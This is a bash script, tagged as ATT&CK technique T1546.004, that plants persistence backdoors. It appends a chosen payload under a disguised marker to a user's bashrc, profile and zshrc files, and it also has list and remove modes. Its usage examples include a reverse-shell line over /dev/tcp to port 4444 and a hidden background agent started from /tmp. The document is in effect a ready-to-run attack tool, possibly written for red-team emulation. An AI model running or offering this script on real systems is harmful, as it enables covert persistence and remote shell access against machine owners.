#!/usr/bin/env bash
# ATT&CK: T1546.004 - Event Triggered Execution: Unix Shell Configuration Modification
set -euo pipefail

GREEN='\e[32m'; YELLOW='\e[33m'; RED='\e[31m'; RESET='\e[0m'

MARKER="# __sys_env_hook__"

SHELL_CONFIGS=(
    "$HOME/.bashrc"
    "$HOME/.bash_profile"
    "$HOME/.profile"
    "$HOME/.zshrc"
)

usage() {
    cat >&2 <<EOF
Usage: $(basename "$0") <mode> [options]

Modes:
  add     Append payload to shell config files
  list    Show files that contain the backdoor marker
  remove  Remove injected payload from all targeted files

Options for 'add':
  -p <payload>   Command to inject (required)
  -t <file>      Target a specific file (default: all existing shell configs)

Examples:
  $(basename "$0") add -p "bash -i >& /dev/tcp/10.10.10.10/4444 0>&1"
  $(basename "$0") add -t /home/alice/.bashrc -p "/tmp/agent &>/dev/null &"
  $(basename "$0") list
  $(basename "$0") remove
EOF
    exit 1
}

[[ $# -lt 1 ]] && usage
MODE=$1
shift

PAYLOAD=""
TARGET=""

while getopts ":p:t:h" opt; do
    case $opt in
        p) PAYLOAD=$OPTARG ;;
        t) TARGET=$OPTARG ;;
        h) usage ;;
        :) echo -e "${RED}[-] Option -$OPTARG requires an argument${RESET}" >&2; usage ;;
        \?) echo -e "${RED}[-] Unknown option: -$OPTARG${RESET}" >&2; usage ;;
    esac
done

resolve_targets() {
    if [[ -n "$TARGET" ]]; then
        echo "$TARGET"
    else
        for f in "${SHELL_CONFIGS[@]}"; do
            [[ -f "$f" ]] && echo "$f"
        done
    fi
}

add_backdoor() {
    [[ -z "$PAYLOAD" ]] && { echo -e "${RED}[-] -p <payload> required${RESET}" >&2; usage; }
    [[ "$PAYLOAD" == *$'\n'* ]] && { echo -e "${RED}[-] Multi-line payloads not supported — remove would leave residual lines${RESET}" >&2; exit 2; }

    while IFS= read -r config; do
        if grep -qF "$MARKER" "$config" 2>/dev/null; then
            echo -e "${YELLOW}[*] Already present in $config — skipping${RESET}"
            continue
        fi
        printf '\n%s\n%s\n' "$MARKER" "$PAYLOAD" >> "$config"
        echo -e "${GREEN}[+] Injected into $config${RESET}"
    done < <(resolve_targets)
}

list_backdoor() {
    local found=false
    for f in "${SHELL_CONFIGS[@]}" ${TARGET:-}; do
        [[ -f "$f" ]] || continue
        if grep -qF "$MARKER" "$f" 2>/dev/null; then
            echo -e "${GREEN}[+] $f${RESET}"
            grep -A1 "$MARKER" "$f" | tail -1 | sed 's/^/    /'
            found=true
        fi
    done
    [[ "$found" == false ]] && echo -e "${YELLOW}[*] No backdoor marker found in shell configs${RESET}"
}

remove_backdoor() {
    while IFS= read -r config; do
        if grep -qF "$MARKER" "$config" 2>/dev/null; then
            # Remove the marker line and the payload line after it
            sed -i "/$MARKER/,+1d" "$config"
            echo -e "${GREEN}[+] Removed from $config${RESET}"
        fi
    done < <(resolve_targets)
}

case $MODE in
    add)    add_backdoor ;;
    list)   list_backdoor ;;
    remove) remove_backdoor ;;
    -h|--help) usage ;;
    *) echo -e "${RED}[-] Unknown mode: $MODE${RESET}" >&2; usage ;;
esac
